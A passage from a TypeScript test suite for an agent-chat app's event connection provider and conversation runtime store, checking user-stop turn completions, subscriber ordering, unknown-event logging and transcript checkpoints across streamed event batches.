      42,
      {
        id: "user-a",
        role: "user",
        blocks: [{ type: "text", text: "turn A" }],
        timestamp: "2026-08-25T07:31:49.000Z",
      },
      "turn-a"
    )
    const replyA: LiveMessage = {
      id: "reply-a",
      role: "assistant",
      content: [{ type: "text", text: "partial A" }],
      startedAt: 1_700_000_000_000,
    }
    runtimeActions.setLiveMessage(42, replyA, true)
    noteUserStopTurnOwnership(42)
    runtimeActions.completeTurn(42, replyA)
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "user-b",
        role: "user",
        blocks: [{ type: "text", text: "turn B" }],
        timestamp: "2026-08-25T07:31:50.000Z",
      },
      "turn-b"
    )

    try {
      await mountDesktopOwner("owner-conn", TAB, "sess-1", 42, <RawProbe />)
      h.actions!.registerLiveSinks(TAB, {
        canonical: (message, isLive) => {
          runtimeActions.setLiveMessage(42, message, isLive)
          return (
            useConversationRuntimeStore.getState().byConversationId.get(42)
              ?.liveMessage === message
          )
        },
        transcript: createLiveTranscriptFrameSink(42, "owner-conn"),
      })

      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "owner-conn",
              seq: 1,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 2, "reply B in progress"),
          ])
        )
        h.runAnimationFrame()
      })
      const liveB = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)?.liveMessage
      expect(liveB?.content).toEqual([
        { type: "text", text: "reply B in progress" },
      ])
      expect(liveTranscriptStore.getConversation(42)?.status).toBe("streaming")

      act(() => {
        h.emitDesktopBatch(
          batch(2, [
            {
              connection_id: "owner-conn",
              seq: 3,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "cancelled",
              mark_awaiting_reply: false,
              termination_source: "user_stop",
              provider_turn_id: "provider-a",
            },
          ])
        )
        h.runAnimationFrame()
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(runtime?.activeTurnToken).toBe("turn-b")
      expect(runtime?.optimisticTurns.map((turn) => turn.id)).toEqual([
        "user-b",
      ])
      expect(runtime?.liveMessage).toBe(liveB)
      expect(
        runtime?.localTurns
          .filter((turn) => turn.role === "assistant")
          .map((turn) => turn.blocks)
      ).toEqual([[{ type: "text", text: "partial A" }]])
      expect(liveTranscriptStore.getConversation(42)?.status).toBe("streaming")
      expect(h.store!.getConnection(TAB)).toMatchObject({
        status: "prompting",
        lastAppliedSeq: 3,
      })
      expect(rawSeqs).toContain(3)

      act(() => {
        h.emitDesktopBatch(batch(3, [content("owner-conn", 4, " + tail")]))
        h.runAnimationFrame()
      })

      expect(
        useConversationRuntimeStore.getState().byConversationId.get(42)
          ?.liveMessage?.content
      ).toEqual([{ type: "text", text: "reply B in progress + tail" }])
      expect(h.store!.getConnection(TAB)).toMatchObject({
        status: "prompting",
        lastAppliedSeq: 4,
      })
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("promotes an accepted user-stop completion through its ownership fence", async () => {
    const {
      noteUserStopTurnOwnership,
      useConversationRuntimeStore,
      resetConversationRuntimeStore,
    } = await import("@/stores/conversation-runtime-store")
    const { createLiveTranscriptFrameSink, liveTranscriptStore } =
      await import("@/stores/live-transcript-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess-1")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "user-a",
        role: "user",
        blocks: [{ type: "text", text: "cancel turn A" }],
        timestamp: "2026-08-25T07:31:49.000Z",
      },
      "turn-a"
    )
    noteUserStopTurnOwnership(42)

    try {
      await mountDesktopOwner("owner-conn", TAB, "sess-1", 42)
      h.actions!.registerLiveSinks(TAB, {
        canonical: (message, isLive) => {
          runtimeActions.setLiveMessage(42, message, isLive)
          return (
            useConversationRuntimeStore.getState().byConversationId.get(42)
              ?.liveMessage === message
          )
        },
        transcript: createLiveTranscriptFrameSink(42, "owner-conn"),
      })
      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "owner-conn",
              seq: 1,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 2, "cancelled final content"),
            {
              connection_id: "owner-conn",
              seq: 3,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "cancelled",
              mark_awaiting_reply: false,
              termination_source: "user_stop",
              provider_turn_id: null,
            },
          ])
        )
        h.runAnimationFrame()
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(runtime?.optimisticTurns).toEqual([])
      expect(runtime?.liveMessage).toBeNull()
      expect(runtime?.localTurns.slice(-1)[0]).toMatchObject({
        role: "assistant",
        blocks: [{ type: "text", text: "cancelled final content" }],
        outcome: { source: "user_stop", stop_reason: "cancelled" },
      })
      expect(liveTranscriptStore.getConversation(42)).toBeNull()
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("does not apply user-stop completion to a same-session runtime with another live turn", async () => {
    const {
      noteUserStopTurnOwnership,
      useConversationRuntimeStore,
      resetConversationRuntimeStore,
    } = await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    for (const [conversationId, userId, text, token] of [
      [42, "user-owner", "owner prompt", "turn-owner"],
      [43, "user-other", "other prompt", "turn-other"],
    ] as const) {
      runtimeActions.setExternalId(conversationId, "sess-1")
      runtimeActions.appendOptimisticTurn(
        conversationId,
        {
          id: userId,
          role: "user",
          blocks: [{ type: "text", text }],
          timestamp: "2026-08-25T07:31:49.000Z",
        },
        token
      )
    }
    const otherLive: LiveMessage = {
      id: "reply-other",
      role: "assistant",
      content: [{ type: "text", text: "other reply" }],
      startedAt: 1_700_000_000_000,
    }
    runtimeActions.setLiveMessage(43, otherLive, true)

    try {
      await mountDesktopOwner("owner-conn", TAB, "sess-1", 42)
      h.actions!.registerLiveMessageSink(TAB, (message, isLive) => {
        runtimeActions.setLiveMessage(42, message, isLive)
        return (
          useConversationRuntimeStore.getState().byConversationId.get(42)
            ?.liveMessage === message
        )
      })

      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "owner-conn",
              seq: 1,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 2, "owner reply"),
          ])
        )
        h.runAnimationFrame()
      })
      noteUserStopTurnOwnership(42)
      noteUserStopTurnOwnership(43)

      act(() => {
        h.emitDesktopBatch(
          batch(2, [
            {
              connection_id: "owner-conn",
              seq: 3,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "cancelled",
              mark_awaiting_reply: false,
              termination_source: "user_stop",
              provider_turn_id: null,
            },
          ])
        )
        h.runAnimationFrame()
      })

      const owner = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      const other = useConversationRuntimeStore
        .getState()
        .byConversationId.get(43)
      expect(owner?.localTurns.slice(-1)[0]).toMatchObject({
        role: "assistant",
        blocks: [{ type: "text", text: "owner reply" }],
        outcome: { source: "user_stop", stop_reason: "cancelled" },
      })
      expect(other?.localTurns).toEqual([])
      expect(other?.optimisticTurns.map((turn) => turn.id)).toEqual([
        "user-other",
      ])
      expect(other?.liveMessage).toBe(otherLive)
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("completes a user-stop step before mirroring the next turn in the same frame", async () => {
    const {
      noteUserStopTurnOwnership,
      useConversationRuntimeStore,
      resetConversationRuntimeStore,
    } = await import("@/stores/conversation-runtime-store")
    const { createLiveTranscriptFrameSink, liveTranscriptStore } =
      await import("@/stores/live-transcript-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess-1")
    runtimeActions.appendOptimisticTurn(
      42,
      {
        id: "user-a",
        role: "user",
        blocks: [{ type: "text", text: "cancel A" }],
        timestamp: "2026-08-25T07:31:49.000Z",
      },
      "turn-a"
    )
    noteUserStopTurnOwnership(42)

    try {
      await mountDesktopOwner("owner-conn", TAB, "sess-1", 42)
      h.actions!.registerLiveSinks(TAB, {
        canonical: (message, isLive) => {
          runtimeActions.setLiveMessage(42, message, isLive)
          return (
            useConversationRuntimeStore.getState().byConversationId.get(42)
              ?.liveMessage === message
          )
        },
        transcript: createLiveTranscriptFrameSink(42, "owner-conn"),
      })

      act(() => {
        h.emitDesktopBatch(
          batch(1, [
            {
              connection_id: "owner-conn",
              seq: 1,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 2, "cancelled reply A"),
            {
              connection_id: "owner-conn",
              seq: 3,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "cancelled",
              mark_awaiting_reply: false,
              termination_source: "user_stop",
              provider_turn_id: null,
            },
            {
              connection_id: "owner-conn",
              seq: 4,
              type: "status_changed",
              status: "prompting",
            },
            content("owner-conn", 5, "reply B in progress"),
          ])
        )
        h.runAnimationFrame()
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(
        runtime?.localTurns.map((turn) => ({
          role: turn.role,
          blocks: turn.blocks,
          outcome: turn.outcome,
        }))
      ).toEqual([
        {
          role: "user",
          blocks: [{ type: "text", text: "cancel A" }],
          outcome: undefined,
        },
        {
          role: "assistant",
          blocks: [{ type: "text", text: "cancelled reply A" }],
          outcome: {
            status: "interrupted",
            stop_reason: "cancelled",
            source: "user_stop",
            provider_turn_id: null,
          },
        },
      ])
      expect(runtime?.liveMessage?.content).toEqual([
        { type: "text", text: "reply B in progress" },
      ])
      expect(h.store!.getConnection(TAB)?.status).toBe("prompting")
      expect(liveTranscriptStore.getConversation(42)).toMatchObject({
        status: "streaming",
      })
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("raw subscribers run after commit in original envelope order", async () => {
    h.eventStreamValue = null
    h.acpConnect.mockResolvedValue("owner-conn")

    const seen: Array<{ seq: number; cursor: number }> = []
    const { useAcpEvent } = await import("@/contexts/acp-connections-context")

    function RawProbe() {
      useAcpEvent((event) => {
        const conn = h.store?.getConnection(TAB)
        seen.push({
          seq: event.seq,
          cursor: conn?.lastAppliedSeq ?? -1,
        })
      })
      return null
    }

    render(
      <AcpConnectionsProvider>
        <Probe />
        <RawProbe />
      </AcpConnectionsProvider>
    )
    await act(async () => {
      await Promise.resolve()
      await Promise.resolve()
    })
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    act(() => {
      h.emitDesktopBatch(
        batch(1, [
          {
            connection_id: "owner-conn",
            seq: 1,
            type: "status_changed",
            status: "prompting",
          },
        ])
      )
      h.runAnimationFrame()
    })
    seen.length = 0

    act(() => {
      h.emitDesktopBatch(
        batch(9, [
          content("owner-conn", 2, "a"),
          thinking("owner-conn", 3, "b"),
        ])
      )
      h.runAnimationFrame()
    })

    // After commit, cursor is highest applied seq (3); both raw callbacks see it.
    expect(seen).toEqual([
      { seq: 2, cursor: 3 },
      { seq: 3, cursor: 3 },
    ])
  })

  it("raw useAcpEvent subscriber receives error terminal:true unchanged", async () => {
    h.eventStreamValue = null
    h.acpConnect.mockResolvedValue("owner-conn")

    const seen: Array<{ type: string; terminal?: boolean }> = []
    const { useAcpEvent } = await import("@/contexts/acp-connections-context")

    function RawProbe() {
      useAcpEvent((event) => {
        if (event.type === "error") {
          seen.push({ type: event.type, terminal: event.terminal })
        } else {
          seen.push({ type: event.type })
        }
      })
      return null
    }

    render(
      <AcpConnectionsProvider>
        <Probe />
        <RawProbe />
      </AcpConnectionsProvider>
    )
    await act(async () => {
      await Promise.resolve()
      await Promise.resolve()
    })
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    act(() => {
      h.emitDesktopBatch(
        batch(1, [
          {
            connection_id: "owner-conn",
            seq: 1,
            type: "error",
            message: "agent exited",
            agent_type: "codex",
            code: "process_exited",
            terminal: true,
          },
        ])
      )
      h.runAnimationFrame()
    })

    expect(seen).toEqual([{ type: "error", terminal: true }])
  })

  it("unknown event advances cursor, reaches raw subscribers, logs only type", async () => {
    h.eventStreamValue = null
    h.acpConnect.mockResolvedValue("owner-conn")
    const seen: number[] = []
    const { useAcpEvent } = await import("@/contexts/acp-connections-context")
    const warn = vi.spyOn(console, "warn").mockImplementation(() => {})

    function RawProbe() {
      useAcpEvent((event) => {
        seen.push(event.seq)
      })
      return null
    }

    render(
      <AcpConnectionsProvider>
        <Probe />
        <RawProbe />
      </AcpConnectionsProvider>
    )
    await act(async () => {
      await Promise.resolve()
      await Promise.resolve()
    })
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    act(() => {
      h.emitDesktopBatch(
        batch(1, [
          {
            connection_id: "owner-conn",
            seq: 1,
            // @ts-expect-error intentional unknown wire type
            type: "future_extension_event",
            secret_payload: "must-not-log",
          },
        ])
      )
      h.runAnimationFrame()
    })

    expect(h.store!.getConnection(TAB)?.lastAppliedSeq).toBe(1)
    expect(seen).toEqual([1])
    expect(warn).toHaveBeenCalledWith("[acp-context] unknown ACP event type", {
      type: "future_extension_event",
    })
    const logged = JSON.stringify(warn.mock.calls)
    expect(logged).not.toContain("secret_payload")
    expect(logged).not.toContain("must-not-log")
    warn.mockRestore()
  })

  it("delegation operational no-store events fan out without unknown warnings", async () => {
    h.eventStreamValue = null
    h.acpConnect.mockResolvedValue("owner-conn")
    const seen: string[] = []
    const { useAcpEvent } = await import("@/contexts/acp-connections-context")
    const warn = vi.spyOn(console, "warn").mockImplementation(() => {})
    const { emptyRuntimeStats } = await import("@/lib/types")

    function RawProbe() {
      useAcpEvent((event) => {
        seen.push(event.type)
      })
      return null
    }

    render(
      <AcpConnectionsProvider>
        <Probe />
        <RawProbe />
      </AcpConnectionsProvider>
    )
    await act(async () => {
      await Promise.resolve()
      await Promise.resolve()
    })
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    const startedAt = "2026-07-19T00:00:00.000Z"
    act(() => {
      h.emitDesktopBatch(
        batch(1, [
          {
            connection_id: "owner-conn",
            seq: 1,
            type: "delegation_observation_changed",
            parent_tool_use_id: "pt-1",
            task_id: "task-1",
            observation: "active",
            last_agent_activity_at: startedAt,
          },
          {
            connection_id: "owner-conn",
            seq: 2,
            type: "delegation_runtime_stats_changed",
            parent_tool_use_id: "pt-1",
            task_id: "task-1",
            runtime_stats: emptyRuntimeStats(startedAt),
          },
          {
            connection_id: "owner-conn",
            seq: 3,
            type: "delegation_attention_changed",
            parent_tool_use_id: "pt-1",
            task_id: "task-1",
            attention_request: null,
          },
        ])
      )
      h.runAnimationFrame()
    })

    expect(seen).toEqual([
      "delegation_observation_changed",
      "delegation_runtime_stats_changed",
      "delegation_attention_changed",
    ])
    expect(h.store!.getConnection(TAB)?.lastAppliedSeq).toBe(3)
    // Must not warn as unknown — raw subscribers still receive them.
    expect(warn).not.toHaveBeenCalledWith(
      "[acp-context] unknown ACP event type",
      expect.anything()
    )
    // availability_changed stays a store-mutating path (not part of this set).
    const logged = JSON.stringify(warn.mock.calls)
    expect(logged).not.toContain("delegation_observation_changed")
    expect(logged).not.toContain("delegation_runtime_stats_changed")
    expect(logged).not.toContain("delegation_attention_changed")
    warn.mockRestore()
  })

  it("one raw subscriber throwing does not stop later subscribers", async () => {
    h.eventStreamValue = null
    h.acpConnect.mockResolvedValue("owner-conn")
    const second = vi.fn()
    const { useAcpEvent } = await import("@/contexts/acp-connections-context")
    const errSpy = vi.spyOn(console, "error").mockImplementation(() => {})

    function RawProbes() {
      useAcpEvent(() => {
        throw new Error("boom")
      })
      useAcpEvent(second)
      return null
    }

    render(
      <AcpConnectionsProvider>
        <Probe />
        <RawProbes />
      </AcpConnectionsProvider>
    )
    await act(async () => {
      await Promise.resolve()
      await Promise.resolve()
    })
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    act(() => {
      h.emitDesktopBatch(
        batch(1, [
          {
            connection_id: "owner-conn",
            seq: 1,
            type: "status_changed",
            status: "connected",
          },
        ])
      )
      h.runAnimationFrame()
    })

    expect(second).toHaveBeenCalled()
    errSpy.mockRestore()
  })

  it("runtime failure never starts the legacy listener", async () => {
    h.eventStreamValue = null
    h.acpConnect.mockResolvedValue("owner-conn")
    const { subscribeDesktopAcpEvents } =
      await import("@/lib/transport/desktop-acp-events")

    render(
      <AcpConnectionsProvider>
        <Probe />
      </AcpConnectionsProvider>
    )
    await act(async () => {
      await Promise.resolve()
      await Promise.resolve()
    })
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    const callsBefore = vi.mocked(subscribeDesktopAcpEvents).mock.calls.length

    act(() => {
      h.emitDesktopFailure({
        generation: 1,
        reason: "batch_emit_failed",
        affected: [{ connection_id: "owner-conn", first_seq: 1, last_seq: 3 }],
      })
    })

    // Failure must not re-subscribe (no hot-switch / no legacy acp://event).
    expect(vi.mocked(subscribeDesktopAcpEvents).mock.calls.length).toBe(
      callsBefore
    )
    expect(h.pushAlert).toHaveBeenCalled()
  })

  describe("delegation suspension transcript checkpoints", () => {
    it("checkpoints a suspended stage before the next desktop continuation", async () => {
      const { useConversationRuntimeStore, resetConversationRuntimeStore } =
        await import("@/stores/conversation-runtime-store")
      resetConversationRuntimeStore()
      const runtimeActions = useConversationRuntimeStore.getState().actions
      runtimeActions.setExternalId(42, "sess-1")

      try {
        await mountDesktopOwner("owner-conn", TAB, "sess-1", 42)
        const published: Array<{
          message: LiveMessage
          isLive: boolean
        }> = []
        h.actions!.registerLiveSinks(TAB, {
          runtimeConversationId: 42,
          canonical: (message, isLive) => {
            published.push({ message, isLive })
            runtimeActions.setLiveMessage(42, message, isLive)
            return (
              useConversationRuntimeStore.getState().byConversationId.get(42)
                ?.liveMessage === message
            )
          },
        })
        h.sendSystemNotification.mockClear()

        act(() => {
          h.emitDesktopBatch(
            batch(1, [
              {
                connection_id: "owner-conn",
                seq: 1,
                type: "session_started",
                session_id: "sess-1",
              },
              status("owner-conn", 2, "prompting"),
              content("owner-conn", 3, "stage A"),
              status("owner-conn", 4, "connected"),
            ])
          )
          h.runAnimationFrame()
        })

        let runtime = useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)
        const stageATurn = runtime?.localTurns[0]
        expect(runtime?.localTurns).toEqual([
          {
            id: expect.stringMatching(/^live-42-/),
            role: "assistant",
            blocks: [{ type: "text", text: "stage A" }],
            timestamp: expect.any(String),
          },
        ])
        expect(runtime?.optimisticTurns).toEqual([])
        expect(runtime?.liveMessage).toBeNull()
        expect(runtime?.syncState).toBe("idle")
        expect(h.store!.getConnection(TAB)).toMatchObject({
          status: "connected",
          acceptedCompletionMessageId: null,
          acceptedCompletionRuntimeConversationIds: null,
          sessionFailures: [],
          pendingQuestion: null,
          pendingAskQuestion: null,
        })
        expect(h.sendSystemNotification).not.toHaveBeenCalled()

        published.length = 0
        act(() => {
          h.emitDesktopBatch(
            batch(2, [
              content("owner-conn", 5, "late out-of-turn text"),
              status("owner-conn", 6, "prompting"),
              content("owner-conn", 7, "stage B"),
            ])
          )
          h.runAnimationFrame()
        })

        runtime = useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)
        expect(runtime?.localTurns).toHaveLength(1)
        expect(runtime?.localTurns[0]).toBe(stageATurn)
        expect(runtime?.liveMessage?.content).toEqual([
          { type: "text", text: "stage B" },
        ])
        expect(
          published.map(({ message }) =>
            message.content
              .map((block) => (block.type === "text" ? block.text : ""))
              .join("")
          )
        ).toEqual(["stage B"])
      } finally {
        resetConversationRuntimeStore()
      }
    })

    it("preserves distinct live checkpoints with identical assistant text", async () => {
      const { useConversationRuntimeStore, resetConversationRuntimeStore } =
        await import("@/stores/conversation-runtime-store")
      resetConversationRuntimeStore()
      const runtimeActions = useConversationRuntimeStore.getState().actions
      runtimeActions.setExternalId(42, "sess-1")

      try {
        await mountDesktopOwner("owner-conn", TAB, "sess-1", 42)
        h.actions!.registerLiveSinks(TAB, {
          runtimeConversationId: 42,
          canonical: (message, isLive) => {
            runtimeActions.setLiveMessage(42, message, isLive)
            return (
              useConversationRuntimeStore.getState().byConversationId.get(42)
                ?.liveMessage === message
            )
          },
        })

        act(() => {
          h.emitDesktopBatch(
            batch(1, [
              {
                connection_id: "owner-conn",
                seq: 1,
                type: "session_started",
                session_id: "sess-1",
              },
              status("owner-conn", 2, "prompting"),
              content("owner-conn", 3, "same reply"),
              status("owner-conn", 4, "connected"),
              status("owner-conn", 5, "prompting"),
              content("owner-conn", 6, "same reply"),
              status("owner-conn", 7, "connected"),
            ])
          )
          h.runAnimationFrame()
        })

        const runtime = useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)
        const assistantTurns =
          runtime?.localTurns.filter((turn) => turn.role === "assistant") ?? []
        expect(assistantTurns.map((turn) => turn.blocks)).toEqual([
          [{ type: "text", text: "same reply" }],
          [{ type: "text", text: "same reply" }],
        ])
        expect(assistantTurns[0]?.id).not.toBe(assistantTurns[1]?.id)
        expect(runtime?.liveMessage).toBeNull()
      } finally {
        resetConversationRuntimeStore()
      }
    })

    it("preserves checkpoint identity in a coalesced continuation frame", async () => {
      const { useConversationRuntimeStore, resetConversationRuntimeStore } =
        await import("@/stores/conversation-runtime-store")
      resetConversationRuntimeStore()
      const runtimeActions = useConversationRuntimeStore.getState().actions
      runtimeActions.setExternalId(42, "sess-1")

      try {
        await mountDesktopOwner("owner-conn", TAB, "sess-1", 42)
        const published: Array<{
          message: LiveMessage
          isLive: boolean
        }> = []
        h.actions!.registerLiveSinks(TAB, {
          runtimeConversationId: 42,
          canonical: (message, isLive) => {
            published.push({ message, isLive })
            runtimeActions.setLiveMessage(42, message, isLive)
            return (
              useConversationRuntimeStore.getState().byConversationId.get(42)
                ?.liveMessage === message
            )
          },
        })

        act(() => {
          h.emitDesktopBatch(
            batch(1, [
              {
                connection_id: "owner-conn",
                seq: 1,
                type: "session_started",
                session_id: "sess-1",
              },
              status("owner-conn", 2, "prompting"),
              content("owner-conn", 3, "stage A"),
              status("owner-conn", 4, "connected"),
              status("owner-conn", 5, "prompting"),
              content("owner-conn", 6, "stage B"),
            ])
          )
          h.runAnimationFrame()
        })

        expect(published).toHaveLength(2)
        const checkpointMessage = published[0]!.message
        const currentMessage = published[1]!.message
        const runtime = useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)
        expect(runtime?.localTurns).toEqual([
          {
            id: `live-42-${checkpointMessage.id}`,
            role: "assistant",
            blocks: [{ type: "text", text: "stage A" }],
            timestamp: expect.any(String),
          },
        ])
        expect(runtime?.liveMessage).toBe(currentMessage)
        expect(h.store!.getConnection(TAB)?.liveMessage).toBe(currentMessage)
        expect(checkpointMessage.id).not.toBe(currentMessage.id)
        expect(published.map(({ isLive }) => isLive)).toEqual([true, true])
      } finally {
        resetConversationRuntimeStore()
      }
    })

    it("honors canonical rejection at the checkpoint boundary", async () => {
      const { useConversationRuntimeStore, resetConversationRuntimeStore } =
        await import("@/stores/conversation-runtime-store")
      resetConversationRuntimeStore()
      const runtimeActions = useConversationRuntimeStore.getState().actions
      runtimeActions.setExternalId(42, "sess-1")
      let rejectBoundary = false

      try {
        await mountDesktopOwner("owner-conn", TAB, "sess-1", 42)
        const canonical = vi.fn((message: LiveMessage, isLive: boolean) => {
          if (rejectBoundary) return false
          runtimeActions.setLiveMessage(42, message, isLive)
          return (
            useConversationRuntimeStore.getState().byConversationId.get(42)
              ?.liveMessage === message
          )
        })
        h.actions!.registerLiveSinks(TAB, {
          runtimeConversationId: 42,
          canonical,
        })

        act(() => {
          h.emitDesktopBatch(
            batch(1, [
              {
                connection_id: "owner-conn",
                seq: 1,
                type: "session_started",
                session_id: "sess-1",
              },
              {
                connection_id: "owner-conn",
                seq: 2,
                type: "user_message",
                message_id: "rejected-user-1",
                blocks: [{ type: "text", text: "stale prompt" }],
              },
              status("owner-conn", 3, "prompting"),
              content("owner-conn", 4, "stage A"),
            ])
          )
          h.runAnimationFrame()
        })
        const stageA = useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)?.liveMessage
        expect(stageA).not.toBeNull()

        rejectBoundary = true
        canonical.mockClear()
        act(() => {
          h.emitDesktopBatch(batch(2, [status("owner-conn", 5, "connected")]))
          h.runAnimationFrame()
        })

        expect(canonical).toHaveBeenCalledTimes(1)
        expect(canonical.mock.calls[0]![0]).toBe(stageA)
        expect(canonical.mock.calls[0]![1]).toBe(true)
        const runtime = useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)
        expect(runtime?.liveMessage).toBe(stageA)
        expect(runtime?.localTurns).toEqual([])
        expect(runtime?.optimisticTurns).toEqual([])
      } finally {
        resetConversationRuntimeStore()
      }
    })

    it("checkpoints hidden stages during Web replay and live delivery", async () => {
      const { useConversationRuntimeStore, resetConversationRuntimeStore } =
        await import("@/stores/conversation-runtime-store")
      resetConversationRuntimeStore()
      const runtimeActions = useConversationRuntimeStore.getState().actions
      runtimeActions.setExternalId(42, "sess-1")

      try {
        h.isDesktop = false
        await mountProvider()
        await act(async () => {
          await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
        })
        const publications: Array<{
          message: LiveMessage
          isLive: boolean
        }> = []
        h.actions!.registerLiveSinks(TAB, {
          runtimeConversationId: 42,
          canonical: (message, isLive) => {
            publications.push({ message, isLive })
            runtimeActions.setLiveMessage(42, message, isLive)
            return (
              useConversationRuntimeStore.getState().byConversationId.get(42)
                ?.liveMessage === message
            )
          },
        })
        const handlers = latestAttachHandlers()

        act(() => {
          handlers.onReplay(
            [
              {
                connection_id: "conn",
                seq: 1,
                type: "session_started",
                session_id: "sess-1",
              },
              {
                connection_id: "conn",
                seq: 2,
                type: "prompt_dispatch_started",
                generation: 1,
                turn: {
                  turn_id: "turn-1",
                  queue_item_id: "queue-1",
                  enqueue_seq: 1,
                  client_message_id: "viewer-user-1",
                  stop_requested: false,
                },
              },
              {
                connection_id: "conn",
                seq: 3,
                type: "user_message",
                message_id: "viewer-user-1",
                blocks: [{ type: "text", text: "check this" }],
              },
              status("conn", 4, "prompting"),
              content("conn", 5, "stage A"),
              status("conn", 6, "connected"),
              status("conn", 7, "prompting"),
              content("conn", 8, "stage B"),
              status("conn", 9, "connected"),
            ],
            9,
            0
          )
        })
        act(() => {
          for (const envelope of [
            status("conn", 10, "prompting"),
            content("conn", 11, "stage C"),
            status("conn", 12, "connected"),
            status("conn", 13, "prompting"),
            content("conn", 14, "stage D"),
            {
              connection_id: "conn",
              seq: 15,
              type: "usage_update" as const,
              used: 1,
              size: 100,
            },
          ]) {
            handlers.onEvent(envelope)
          }
        })

        const runtime = useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)
        expect(
          runtime?.localTurns.map((turn) => ({
            role: turn.role,
            blocks: turn.blocks,
          }))
        ).toEqual([
          {
            role: "user",
            blocks: [{ type: "text", text: "check this" }],
          },
          {
            role: "assistant",
            blocks: [{ type: "text", text: "stage A" }],
          },
          {
            role: "assistant",
            blocks: [{ type: "text", text: "stage B" }],
          },
          {
            role: "assistant",
            blocks: [{ type: "text", text: "stage C" }],
          },
        ])
        expect(runtime?.liveMessage?.content).toEqual([
          { type: "text", text: "stage D" },
        ])
        expect(publications.length).toBeGreaterThanOrEqual(4)
        expect(publications.every(({ isLive }) => isLive)).toBe(true)
      } finally {
        resetConversationRuntimeStore()
      }
    })

    it("requires exact post-mirror live ownership", async () => {
      const { useConversationRuntimeStore, resetConversationRuntimeStore } =
        await import("@/stores/conversation-runtime-store")
      resetConversationRuntimeStore()
      const runtimeActions = useConversationRuntimeStore.getState().actions
      runtimeActions.setExternalId(42, "sess-1")
      runtimeActions.appendOptimisticTurn(
        42,
        {
          id: "user-in-flight",
          role: "user",
          blocks: [{ type: "text", text: "keep this pending" }],
          timestamp: "2026-08-25T07:31:49.000Z",
        },
        "turn-in-flight"
      )

      try {
        await mountDesktopOwner("owner-conn", TAB, "sess-1", 42)
        const canonical = vi.fn<LiveMessageSink>(() => true)
        h.actions!.registerLiveSinks(TAB, {
          runtimeConversationId: 42,
          canonical,
        })
        act(() => {
          h.emitDesktopBatch(
            batch(1, [
              {
                connection_id: "owner-conn",
                seq: 1,
                type: "session_started",
                session_id: "sess-1",
              },
              status("owner-conn", 2, "prompting"),
              content("owner-conn", 3, "stage A"),
            ])
          )
          h.runAnimationFrame()
        })
        canonical.mockClear()

        act(() => {
          h.emitDesktopBatch(batch(2, [status("owner-conn", 4, "connected")]))
          h.runAnimationFrame()
        })

        expect(canonical).toHaveBeenCalledTimes(1)
        expect(canonical.mock.calls[0]![1]).toBe(true)
        const runtime = useConversationRuntimeStore
          .getState()
          .byConversationId.get(42)
        expect(runtime?.liveMessage).toBeNull()
        expect(runtime?.localTurns).toEqual([])
        expect(runtime?.syncState).toBe("awaiting_persist")
        expect(runtime?.optimisticTurns.map((turn) => turn.id)).toEqual([
          "user-in-flight",
        ])
        expect(h.store!.getConnection(TAB)).toMatchObject({
          acceptedCompletionMessageId: null,
          acceptedCompletionRuntimeConversationIds: null,
        })
      } finally {
        resetConversationRuntimeStore()
      }
    })

    it("promotes an awaiting_persist owner after canonical installs the checkpoint", async () => {
      const { useConversationRuntimeStore, resetConversationRuntimeStore } =
        await import("@/stores/conversation-runtime-store")
      resetConversationRuntimeStore()
      const runtimeActions = useConversationRuntimeStore.getState().actions
      runtimeActions.setExternalId(42, "sess-1")
      runtimeActions.appendOptimisticTurn(
        42,
        {
          id: "user-awaiting",
          role: "user",
          blocks: [{ type: "text", text: "owner prompt" }],
          timestamp: "2026-08-25T07:31:49.000Z",
        },
        "turn-awaiting"
      )
      expect(
        useConversationRuntimeStore.getState().byConversationId.get(42)
          ?.syncState
      ).toBe("awaiting_persist")

      try {
        await mountDesktopOwner("owner-conn", TAB, "sess-1", 42)
        h.actions!.registerLiveSinks(TAB, {
